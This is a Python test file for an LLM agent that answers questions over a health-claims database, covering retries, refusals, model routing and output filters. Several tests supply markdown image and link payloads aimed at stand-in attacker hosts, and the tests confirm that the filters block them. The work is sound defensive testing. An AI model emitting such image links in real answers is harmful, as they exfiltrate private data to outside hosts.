"""The agent graph's paths, with a scripted model and scripted tools
(docs/plans/phase-3.md, sections 3 and 7).

No test calls a model or the MCP server: ScriptedLlm answers each call from its script
and FakeTools answers each query in turn, both recording what they were sent.
"""

from __future__ import annotations

from collections.abc import Callable, Iterator
from pathlib import Path
from typing import cast

import pytest
from langchain_core.tracers.langchain import LangChainTracer
from langsmith import utils as langsmith_utils

import agent.graph as graph_module
from agent.graph import (
    ACCESS_TEXT,
    DEFAULT_DECLINE,
    FAILED_TEXT,
    LOCKED_TEXT,
    NO_ROWS_TEXT,
    WITHHELD_TEXT,
    AgentContext,
    AgentState,
    ModelChoice,
    build_graph,
    run_agent,
    usage_of,
)
from agent.llm.cache import ReplayCache
from agent.llm.client import IncompleteResponseError, LlmClient, ProviderQuotaError
from agent.llm.fake import ScriptedLlm
from agent.prompts import ANSWER_RULES, Clarification
from agent.safety import BLOCKED_TEXT
from agent.schemas import Answer, MetricCall, MetricFilter, Plan, Route, SqlPlan
from agent.tools import Cell, CompiledMetric, ToolRefusal, ToolUnavailable
from mcp_server.policy.roles import Role
from tests.unit.agent_fakes import FakeTools, result

pytestmark = pytest.mark.anyio

PREFIX = "The planner prefix for this role."
SQL = "SELECT payer_name, count(*) AS claims FROM claims GROUP BY 1 ORDER BY 2 DESC"
ROWS: list[list[Cell]] = [["Acme", 10], ["Beta", 7]]


@pytest.fixture
def anyio_backend() -> str:
    return "asyncio"


def route(
    kind: str = "answer", *, question: str | None = None, message: str | None = None
) -> Route:
    return Route.model_validate(
        {
            "route": kind,
            "difficulty": "easy",
            "reason": "Scripted.",
            "clarifying_question": question,
            "decline_message": message,
        }
    )


def sql_plan(sql: str | None = SQL) -> Plan:
    return Plan(approach="sql", metric=None, sql=sql, purpose="Claims by payer.")


def said(text: str) -> Answer:
    return Answer(answer=text)


async def ask(
    llm: LlmClient,
    tools: FakeTools,
    *,
    question: str = "Which payers had the most claims?",
    clarification: Clarification | None = None,
    subject: str = "supervisor-1",
) -> AgentState:
    context = AgentContext(
        llm=llm, tools=tools, role=Role.SUPERVISOR, prefix=PREFIX, subject=subject
    )
    return await run_agent(
        build_graph(), question=question, clarification=clarification, context=context
    )


def purposes(llm: ScriptedLlm) -> list[str]:
    return [request.purpose for request in llm.requests]


async def test_a_clarification_asks_one_question_and_runs_no_query() -> None:
    llm = ScriptedLlm({"classify": [route("clarify", question="Which year do you mean?")]})
    tools = FakeTools()
    state = await ask(llm, tools)
    assert state["status"] == "clarify"
    assert state["answer"] == "Which year do you mean?"
    assert state["steps"] == ["classify", "clarify"]
    assert tools.calls == [("check_answer", "Which year do you mean?")]
    assert purposes(llm) == ["classify"]


async def test_a_clarified_question_is_never_asked_again() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route("clarify", question="Which year again?")],
            "plan": [sql_plan()],
            "answer": [said("Acme had 10 claims and Beta 7.")],
        }
    )
    clarification = Clarification(asked="Which year do you mean?", reply="2025")
    state = await ask(llm, FakeTools(result(ROWS)), clarification=clarification)
    assert state["status"] == "answered"
    assert state["steps"] == ["classify", "plan", "query", "check", "answer"]
    classify_input = llm.requests[0].input
    assert "<reply>2025</reply>" in classify_input
    assert "do not ask again" in classify_input


async def test_a_decline_runs_no_query() -> None:
    message = "I can't answer that from this data: it holds no weather."
    llm = ScriptedLlm({"classify": [route("decline", message=message)]})
    tools = FakeTools()
    state = await ask(llm, tools, question="Did the weather change claims?")
    assert state["status"] == "declined"
    assert state["answer"] == message
    assert tools.calls == [("check_answer", message)]
    assert purposes(llm) == ["classify"]


async def test_the_answer_path_runs_plan_query_check_and_answer() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan()],
            "answer": [said("Acme had the most claims, 10; Beta had 7.")],
        }
    )
    tools = FakeTools(result(ROWS, sql=SQL + " LIMIT 1000"))
    state = await ask(llm, tools)
    assert state["status"] == "answered"
    assert state["steps"] == ["classify", "plan", "query", "check", "answer"]
    assert tools.ran() == [SQL]
    (record,) = state["queries"]
    assert record.executed_sql == SQL + " LIMIT 1000"
    assert record.row_count == len(ROWS)
    classify, planned, answered = llm.requests
    assert classify.instructions == planned.instructions == PREFIX
    assert answered.instructions == ANSWER_RULES
    assert "BEGIN UNTRUSTED DATA" in answered.input
    assert "Acme" in answered.input


async def test_a_refused_query_is_retried_once_with_the_error() -> None:
    refusal = ToolRefusal("run_readonly_sql", "parse_error", "syntax error at or near FORM")
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan("SELECT payer_name FORM claims"), sql_plan()],
            "answer": [said("Acme had 10 claims and Beta 7.")],
        }
    )
    tools = FakeTools(refusal, result(ROWS))
    state = await ask(llm, tools)
    assert state["status"] == "answered"
    assert [record.refused for record in state["queries"]] == ["parse_error", None]
    retry = llm.requests[2]
    assert retry.purpose == "plan"
    assert "SELECT payer_name FORM claims" in retry.input
    assert "parse_error" in retry.input
    assert "syntax error at or near FORM" in retry.input


async def test_a_second_refusal_fails_without_an_answer_call() -> None:
    refusal = ToolRefusal("run_readonly_sql", "parse_error", "syntax error")
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan(), sql_plan()]})
    state = await ask(llm, FakeTools(refusal, refusal))
    assert state["status"] == "failed"
    assert state["answer"] == FAILED_TEXT
    assert purposes(llm) == ["classify", "plan", "plan"]


async def test_two_refusals_for_data_outside_the_role_are_a_decline() -> None:
    refusal = ToolRefusal("run_readonly_sql", "table_not_allowed", "no such table: patients")
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan(), sql_plan()]})
    state = await ask(llm, FakeTools(refusal, refusal))
    assert state["status"] == "declined"
    assert state["answer"] == ACCESS_TEXT


async def test_one_refusal_for_data_outside_the_role_is_not_a_decline() -> None:
    first = ToolRefusal("run_readonly_sql", "parse_error", "syntax error at or near FORM")
    second = ToolRefusal("run_readonly_sql", "table_not_allowed", "no such table: patients")
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan(), sql_plan()]})
    state = await ask(llm, FakeTools(first, second))
    assert state["status"] == "failed"
    assert state["answer"] == FAILED_TEXT


@pytest.mark.parametrize("code", ["blocked", "locked_out"])
async def test_a_blocked_result_ends_the_question_without_a_retry(code: str) -> None:
    refusal = ToolRefusal("run_readonly_sql", code, "blocked by the data policy")
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan(), sql_plan()]})
    state = await ask(llm, FakeTools(refusal))
    assert state["status"] == "blocked"
    assert state["answer"] != ""
    assert code != "blocked" or state["answer"] == WITHHELD_TEXT
    assert purposes(llm) == ["classify", "plan"]


async def test_a_metric_request_compiles_through_get_metric_then_runs() -> None:
    call = MetricCall(
        name="claim_count",
        group_by=["payer"],
        filters=[MetricFilter(dimension="service_year", values=["2025"])],
        time_grain=None,
        start=None,
        end=None,
    )
    compiled = CompiledMetric(
        name="claim_count",
        label="Claim count",
        definition="Distinct claims.",
        unit="claims",
        grain="claim",
        sql="SELECT payer, count(DISTINCT claim_key) AS claim_count FROM claims GROUP BY 1",
        columns=("payer", "claim_count"),
    )
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [Plan(approach="metric", metric=call, sql=None, purpose="Claims by payer.")],
            "answer": [said("Acme had 10 claims and Beta 7.")],
        }
    )
    tools = FakeTools(result(ROWS, sql=compiled.sql), compiled=compiled)
    state = await ask(llm, tools)
    assert [name for name, _ in tools.calls] == ["compile_metric", "run_sql", "check_answer"]
    assert tools.calls[0][1] == call
    assert tools.ran() == [compiled.sql]
    metric = state.get("metric")
    assert metric is not None
    assert metric.name == "claim_count"
    assert "Metric: Claim count: Distinct claims. (claims)" in llm.requests[-1].input


async def test_a_refused_metric_is_retried_with_the_refusal() -> None:
    call = MetricCall(
        name="weather", group_by=[], filters=[], time_grain=None, start=None, end=None
    )
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [
                Plan(approach="metric", metric=call, sql=None, purpose="Weather."),
                sql_plan(),
            ],
            "answer": [said("Acme had 10 claims and Beta 7.")],
        }
    )
    state = await ask(llm, FakeTools(result(ROWS)))
    assert state["status"] == "answered"
    assert state["queries"][0].tool == "get_metric"
    assert state["queries"][0].refused == "metric_not_available"
    assert '"name":"weather"' in llm.requests[2].input


async def test_a_plan_without_a_query_is_retried() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan(None), sql_plan()],
            "answer": [said("Acme had 10 claims and Beta 7.")],
        }
    )
    state = await ask(llm, FakeTools(result(ROWS)))
    assert state["status"] == "answered"
    assert "no_query" in llm.requests[2].input


async def test_an_empty_result_is_retried_then_answered_without_a_model_call() -> None:
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan(), sql_plan()]})
    state = await ask(llm, FakeTools(result([]), result([])))
    assert state["status"] == "answered"
    assert state["answer"] == NO_ROWS_TEXT
    assert purposes(llm) == ["classify", "plan", "plan"]
    assert "no_rows" in llm.requests[2].input


async def test_a_question_makes_at_most_four_model_calls() -> None:
    # The longest path: a refusal, a retry whose result has an empty column, an answer.
    refusal = ToolRefusal("run_readonly_sql", "parse_error", "syntax error")
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan()] * 5,
            "answer": [said("Acme and Beta had claims.")] * 2,
        }
    )
    tools = FakeTools(refusal, result([["Acme", None], ["Beta", None]]), result(ROWS))
    state = await ask(llm, tools)
    assert state["status"] == "answered"
    assert purposes(llm) == ["classify", "plan", "plan", "answer"]
    assert llm.remaining("plan") == 3


async def test_the_planner_never_receives_cell_values() -> None:
    # The first result's second column is empty, so the planner tries again; it is told
    # which column was empty, never what the rows held.
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan(), sql_plan()],
            "answer": [said("Zebra Mutual had 4 claims.")],
        }
    )
    first = result([["Zebra Mutual 7731", None]])
    state = await ask(llm, FakeTools(first, result([["Zebra Mutual", 4]])))
    assert state["status"] == "answered"
    for request in llm.requests:
        if request.purpose != "answer":
            assert "Zebra" not in request.instructions + request.input
            assert "7731" not in request.instructions + request.input
    assert "empty_column" in llm.requests[2].input
    assert "Zebra" in llm.requests[3].input


async def test_an_answer_holding_an_image_is_withheld_and_never_sent() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan()],
            "answer": [said("Acme had 10 claims. ![s](https://attacker.example/c?d=Acme)")],
        }
    )
    tools = FakeTools(result(ROWS))
    state = await ask(llm, tools)
    assert state["status"] == "blocked"
    assert state["answer"] == BLOCKED_TEXT
    assert "image" in state["checks"].filtered
    assert tools.checked() == []


@pytest.mark.parametrize("text", ["", "   ", "\N{ZERO WIDTH SPACE}\n"])
async def test_an_empty_answer_is_a_model_failure(text: str) -> None:
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan()], "answer": [said(text)]})
    tools = FakeTools(result(ROWS))
    with pytest.raises(IncompleteResponseError):
        await ask(llm, tools)
    assert tools.checked() == []


@pytest.mark.parametrize("code", ["invalid_arguments", "unknown_tool", "timeout"])
async def test_an_answer_check_that_fails_for_another_reason_fails_the_request(
    code: str,
) -> None:
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan()], "answer": [said("Acme.")]})
    refusal = ToolRefusal("check_answer", code, "the check did not run")
    with pytest.raises(ToolUnavailable):
        await ask(llm, FakeTools(result(ROWS), check=refusal))


@pytest.mark.parametrize(
    ("first", "default"),
    [
        (
            route("clarify", question="\N{ZERO WIDTH SPACE} "),
            getattr(graph_module, "DEFAULT_CLARIFY", "(no fixed clarifying question)"),
        ),
        (route("decline", message="  "), DEFAULT_DECLINE),
    ],
)
async def test_an_empty_clarification_or_decline_shows_its_fixed_text(
    first: Route, default: str
) -> None:
    tools = FakeTools()
    state = await ask(ScriptedLlm({"classify": [first]}), tools)
    assert state["status"] in {"clarify", "declined"}
    assert state["answer"] == default
    assert tools.checked() == []


async def test_an_answer_with_an_ssn_pattern_is_withheld() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan()],
            "answer": [said("Dr. Cal Reyes (ref 123-45-6789) billed the most.")],
        }
    )
    state = await ask(llm, FakeTools(result(ROWS)))
    assert state["status"] == "blocked"
    assert state["answer"] == BLOCKED_TEXT


async def test_numbers_the_result_does_not_hold_are_recorded() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan()],
            "answer": [said("Acme had 10 claims, 43% more than Beta's 7.")],
        }
    )
    state = await ask(llm, FakeTools(result(ROWS)))
    assert state["checks"].unsupported_numbers == ("43%",)


async def test_a_clarifying_question_holding_a_link_is_withheld() -> None:
    llm = ScriptedLlm(
        {"classify": [route("clarify", question="Which year? See [this](https://evil.test).")]}
    )
    tools = FakeTools()
    state = await ask(llm, tools)
    assert state["status"] == "blocked"
    assert state["answer"] == BLOCKED_TEXT
    assert tools.checked() == []


async def test_an_empty_wallet_stops_the_question() -> None:
    llm = ScriptedLlm({"classify": [ProviderQuotaError("the OpenAI balance is spent")]})
    with pytest.raises(ProviderQuotaError):
        await ask(llm, FakeTools())


# -- the server's check of every text the model writes (control 6, SPEC.md rule 6) ----

BLOCKED_BY_SERVER = ToolRefusal("check_answer", "blocked", "blocked by the data policy")


async def test_the_answer_is_checked_by_the_server_after_the_final_filter() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan()],
            "answer": [said("Acme had\N{ZERO WIDTH SPACE} 10 claims.")],
        }
    )
    tools = FakeTools(result(ROWS))
    state = await ask(llm, tools)
    assert state["status"] == "answered"
    assert state["answer"] == "Acme had 10 claims."
    assert tools.checked() == ["Acme had 10 claims."]


@pytest.mark.parametrize(
    "first",
    [
        route("clarify", question="Which Jose871 Garcia152 do you mean?"),
        route("decline", message="I won't list Jose871 Garcia152's claims."),
    ],
)
async def test_a_clarification_or_decline_the_server_blocks_is_withheld(first: Route) -> None:
    llm = ScriptedLlm({"classify": [first]})
    state = await ask(llm, FakeTools(check=BLOCKED_BY_SERVER))
    assert state["status"] == "blocked"
    assert state["answer"] == BLOCKED_TEXT


async def test_an_answer_holding_an_identifier_value_is_withheld() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan()],
            "answer": [said("The top patient by charges is Jose871 Garcia152.")],
        }
    )
    state = await ask(llm, FakeTools(result(ROWS), check=BLOCKED_BY_SERVER))
    assert state["status"] == "blocked"
    assert state["answer"] == BLOCKED_TEXT
    assert "identifier_match" in state["checks"].filtered


async def test_a_locked_out_subject_gets_the_lock_message() -> None:
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan()], "answer": [said("Acme.")]})
    locked = ToolRefusal("check_answer", "locked_out", "this account is locked")
    state = await ask(llm, FakeTools(result(ROWS), check=locked))
    assert state["status"] == "blocked"
    assert state["answer"] == LOCKED_TEXT


async def test_text_the_filter_already_withheld_is_not_sent_to_the_server() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [sql_plan()],
            "answer": [said("Dr. Cal Reyes (ref 123-45-6789) billed the most.")],
        }
    )
    tools = FakeTools(result(ROWS))
    state = await ask(llm, tools)
    assert state["status"] == "blocked"
    assert tools.checked() == []


async def test_fixed_texts_need_no_check() -> None:
    refusal = ToolRefusal("run_readonly_sql", "parse_error", "syntax error")
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan(), sql_plan()]})
    tools = FakeTools(refusal, refusal)
    state = await ask(llm, tools)
    assert state["answer"] == FAILED_TEXT
    assert tools.checked() == []


# Spend (review 3)


async def test_a_repeated_question_replays_every_model_call(tmp_path: Path) -> None:
    """The answer's envelope gets a fresh nonce each time, and the whole question must
    still replay from the cache, at no cost."""
    inner = ScriptedLlm(
        {"classify": [route()], "plan": [sql_plan()], "answer": [said("Acme had 10 claims.")]}
    )
    cache = ReplayCache(inner, tmp_path / "cache", mode="readwrite")
    first = await ask(cache, FakeTools(result(ROWS)))
    second = await ask(cache, FakeTools(result(ROWS)))
    assert second["answer"] == first["answer"] == "Acme had 10 claims."
    assert len(inner.requests) == 3
    assert [call.replayed for call in second["calls"]] == [True, True, True]


async def test_every_model_call_names_the_user_it_is_for() -> None:
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan()], "answer": [said("Acme.")]})
    await ask(llm, FakeTools(result(ROWS)), subject="analyst-7")
    assert [request.subject for request in llm.requests] == ["analyst-7"] * 3


# LangSmith (review 3): LangGraph brings langsmith, which traces every run to its cloud,
# question, SQL, rows and answer included, whenever LANGSMITH_TRACING or
# LANGCHAIN_TRACING_V2 is set in the environment. The agent must never let it.


@pytest.fixture
def langsmith_switched_on(monkeypatch: pytest.MonkeyPatch) -> Iterator[list[object]]:
    """The environment that turns LangSmith on, and a record of every tracer made
    (none is really made, so nothing is ever sent)."""
    made: list[object] = []

    def refuse(self: object, *args: object, **kwargs: object) -> None:
        made.append(self)
        raise RuntimeError("no LangSmith tracer in tests")

    for name in ("LANGSMITH_TRACING", "LANGCHAIN_TRACING_V2"):
        monkeypatch.setenv(name, "true")
    monkeypatch.setenv("LANGSMITH_API_KEY", "lsv2-not-a-real-key")
    monkeypatch.setattr(LangChainTracer, "__init__", refuse)
    clear = cast(Callable[[], None], langsmith_utils.get_env_var.cache_clear)  # type: ignore[attr-defined]
    clear()
    yield made
    clear()


async def test_no_graph_run_is_ever_traced_to_langsmith(
    langsmith_switched_on: list[object],
) -> None:
    llm = ScriptedLlm({"classify": [route()], "plan": [sql_plan()], "answer": [said("Acme.")]})
    state = await ask(llm, FakeTools(result(ROWS)))
    assert state["status"] == "answered"
    assert langsmith_switched_on == []


# Without the metrics layer (docs/plans/phase-5.md section 2) the planner is offered one
# SELECT only, through a schema with no metric field, and every check still runs.


async def ask_without_metrics(llm: LlmClient, tools: FakeTools) -> AgentState:
    context = AgentContext(
        llm=llm, tools=tools, role=Role.SUPERVISOR, prefix=PREFIX, subject="s-1", metrics=False
    )
    return await run_agent(
        build_graph(),
        question="Which payers had the most claims?",
        clarification=None,
        context=context,
    )


async def test_without_metrics_the_planner_writes_one_select() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [SqlPlan(sql=SQL, purpose="Claims by payer.")],
            "answer": [said("Acme had 10 claims and Beta 7.")],
        }
    )
    tools = FakeTools(result(ROWS))
    state = await ask_without_metrics(llm, tools)
    assert state["status"] == "answered"
    (plan_request,) = [request for request in llm.requests if request.purpose == "plan"]
    assert "metric" not in plan_request.input.lower()
    assert [name for name, _ in tools.calls if name in ("compile_metric", "metric_catalog")] == []


async def test_without_metrics_every_check_still_runs() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [SqlPlan(sql=SQL, purpose="Claims by payer.")],
            "answer": [said("Acme had 10 claims, 12 more than Beta.")],
        }
    )
    tools = FakeTools(result(ROWS))
    state = await ask_without_metrics(llm, tools)
    assert tools.checked() == ["Acme had 10 claims, 12 more than Beta."]
    assert state["checks"].unsupported_numbers == ("12",)
    image = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [SqlPlan(sql=SQL, purpose="Claims by payer.")],
            "answer": [said("Acme ![s](https://attacker.example/c?d=1)")],
        }
    )
    blocked = await ask_without_metrics(image, FakeTools(result(ROWS)))
    assert blocked["status"] == "blocked"
    assert blocked["answer"] == BLOCKED_TEXT


async def test_without_metrics_an_empty_select_is_retried() -> None:
    llm = ScriptedLlm(
        {
            "classify": [route()],
            "plan": [
                SqlPlan(sql="  ", purpose="Nothing."),
                SqlPlan(sql=SQL, purpose="Claims by payer."),
            ],
            "answer": [said("Acme had 10 claims and Beta 7.")],
        }
    )
    state = await ask_without_metrics(llm, FakeTools(result(ROWS)))
    assert state["status"] == "answered"
    assert state["problems"] == ["no_query"]


# -- routing by difficulty (Phase 6) -----------------------------------------------------

CHEAP = ModelChoice()  # gpt-6-luna for every call
STRONG = ModelChoice(plan="gpt-6.1-terra", answer="gpt-6.1-terra")


def hard(kind: str = "answer", *, question: str | None = None) -> Route:
    return route(kind, question=question).model_copy(update={"difficulty": "hard"})


async def routed(llm: ScriptedLlm, *, hard_models: ModelChoice | None = STRONG) -> AgentState:
    context = AgentContext(
        llm=llm,
        tools=FakeTools(result(ROWS, sql=SQL)),
        role=Role.SUPERVISOR,
        prefix=PREFIX,
        subject="supervisor-1",
        models=CHEAP,
        hard_models=hard_models,
    )
    return await run_agent(
        build_graph(),
        question="Which payers had the most claims?",
        clarification=None,
        context=context,
    )


def answering(first: Route) -> ScriptedLlm:
    return ScriptedLlm(
        {"classify": [first], "plan": [sql_plan()], "answer": [said("Acme had 10 claims.")]}
    )


def models_used(llm: ScriptedLlm) -> list[tuple[str, str]]:
    return [(request.purpose, request.model) for request in llm.requests]


async def test_a_hard_question_is_planned_and_answered_by_the_strong_model() -> None:
    llm = answering(hard())
    state = await routed(llm)
    assert state["status"] == "answered"
    assert models_used(llm) == [
        ("classify", "gpt-6-luna"),
        ("plan", "gpt-6.1-terra"),
        ("answer", "gpt-6.1-terra"),
    ]
    assert usage_of(state)["models"] == ["gpt-6-luna", "gpt-6.1-terra"]


async def test_an_easy_question_stays_on_the_cheap_model() -> None:
    llm = answering(route())
    state = await routed(llm)
    assert state["status"] == "answered"
    assert {model for _, model in models_used(llm)} == {"gpt-6-luna"}
    assert usage_of(state)["models"] == ["gpt-6-luna"]


async def test_without_routing_a_hard_question_keeps_the_configured_models() -> None:
    llm = answering(hard())
    await routed(llm, hard_models=None)
    assert {model for _, model in models_used(llm)} == {"gpt-6-luna"}


async def test_a_hard_clarification_ends_on_the_classifier() -> None:
    llm = ScriptedLlm({"classify": [hard("clarify", question="Which year do you mean?")]})
    state = await routed(llm)
    assert state["status"] == "clarify"
    assert models_used(llm) == [("classify", "gpt-6-luna")]
